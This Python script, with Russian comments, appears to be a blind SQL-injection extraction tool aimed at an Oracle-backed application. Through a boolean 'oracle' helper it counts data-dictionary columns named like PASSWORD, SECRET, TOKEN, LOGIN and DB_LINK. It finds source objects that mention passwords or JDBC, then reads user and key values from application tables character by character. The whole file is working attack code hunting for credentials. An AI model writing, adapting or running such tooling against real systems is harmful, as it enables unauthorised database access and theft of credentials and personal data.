"""Чтение словарей Oracle в режиме 'or' (условие не зависит от строки реестра).

Нужен, чтобы читать значения из ALL_SOURCE и ALL_TAB_COLUMNS: в режиме 'anchor'
условие склеивается с фильтром приложения по УНП, и подзапрос к словарю
иногда не отрабатывает.

    python3 pass_read2.py
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_all as pa  # noqa: E402

ROOT = pa.ROOT
OUT = os.path.join(ROOT, 'data', 'grp', 'pass_read2.json')
LOG = os.path.join(ROOT, 'data', 'grp', 'pass_read2.log')


def log(msg):
    with open(LOG, 'a', encoding='utf-8') as fh:
        fh.write('%s  %s\n' % (time.strftime('%H:%M:%S'), msg))
    print(msg, flush=True)


def save(doc):
    with open(OUT, 'w', encoding='utf-8') as fh:
        json.dump(doc, fh, ensure_ascii=False, indent=1)


READS = [
    ('name_src_password', "(SELECT MIN(NAME) FROM ALL_SOURCE WHERE INSTR(TEXT,'assw')!=0)", 40),
    ('owner_src_password', "(SELECT MIN(OWNER) FROM ALL_SOURCE WHERE INSTR(TEXT,'assw')!=0)", 30),
    ('name_jdbc_obj', "(SELECT MIN(NAME) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0)", 40),
    ('owner_jdbc_obj', "(SELECT MIN(OWNER) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0)", 30),
    ('mns04005_vuser', "(SELECT MIN(VUSER) FROM MNS04005)", 40),
    ('tpu11010_nkey', "(SELECT MIN(NKEY) FROM TPU11010)", 40),
    ('t00003_vpusrlist', "(SELECT MIN(VPUSRLIST) FROM T__00003)", 60),
    ('mns04001_vuser', "(SELECT MIN(VUSER) FROM MNS04001)", 40),
]

COUNTS = [
    ('колонка PASSWORD', 'ALL_TAB_COLUMNS', 'COLUMN_NAME', 'ASSWORD'),
    ('колонка PWD', 'ALL_TAB_COLUMNS', 'COLUMN_NAME', 'PWD'),
    ('колонка LOGIN', 'ALL_TAB_COLUMNS', 'COLUMN_NAME', 'LOGIN'),
    ('колонка SECRET', 'ALL_TAB_COLUMNS', 'COLUMN_NAME', 'SECRET'),
    ('колонка TOKEN', 'ALL_TAB_COLUMNS', 'COLUMN_NAME', 'TOKEN'),
    ('колонка DB_LINK', 'ALL_TAB_COLUMNS', 'COLUMN_NAME', 'DB_LINK'),
    ('колонка AUTH', 'ALL_TAB_COLUMNS', 'COLUMN_NAME', 'AUTH'),
    ('объект PASSWORD', 'ALL_SOURCE', 'NAME', 'PASSWORD'),
]


def main():
    budget = 900.0
    args = sys.argv[1:]
    for i, arg in enumerate(args):
        if arg == '--budget' and i + 1 < len(args):
            budget = float(args[i + 1])
    pa.DEADLINE[0] = time.time() + budget
    doc = {}
    if os.path.exists(OUT):
        with open(OUT, encoding='utf-8') as fh:
            doc = json.load(fh)
    doc.setdefault('values', {})
    doc.setdefault('counts', {})
    started = time.time()

    def count_probe(item):
        label, table, column, needle = item
        cond = ("(SELECT COUNT(*) FROM %s WHERE INSTR(%s,'%s')!=0) BETWEEN 1 AND 999"
                % (table, column, needle))
        if not pa.fits(cond, 'or'):
            return label, 'не помещается'
        try:
            return label, bool(pa.oracle(cond, mode='or'))
        except Exception as exc:  # noqa: BLE001
            return label, 'ошибка: %s' % str(exc)[:60]

    def read(item):
        key, expr, maxlen = item
        try:
            with ThreadPoolExecutor(max_workers=6) as pool:
                return key, pa.read_value(expr, pool, 'or', maxlen=maxlen)
        except Exception as exc:  # noqa: BLE001
            return key, 'ошибка: %s' % str(exc)[:70]

    with ThreadPoolExecutor(max_workers=4) as pool:
        for label, value in pool.map(count_probe, COUNTS):
            doc['counts'][label] = value
            log('  %-22s → %s' % (label, value))
            save(doc)

    with ThreadPoolExecutor(max_workers=2) as pool:
        for key, value in pool.map(read, READS):
            doc['values'][key] = value
            log('  %-22s → %r' % (key, value))
            save(doc)

    doc['requests'] = pa.STATS['requests']
    doc['seconds'] = round(time.time() - started, 1)
    save(doc)
    log('итого: запросов %d, %.1f s' % (doc['requests'], doc['seconds']))


if __name__ == '__main__':
    main()
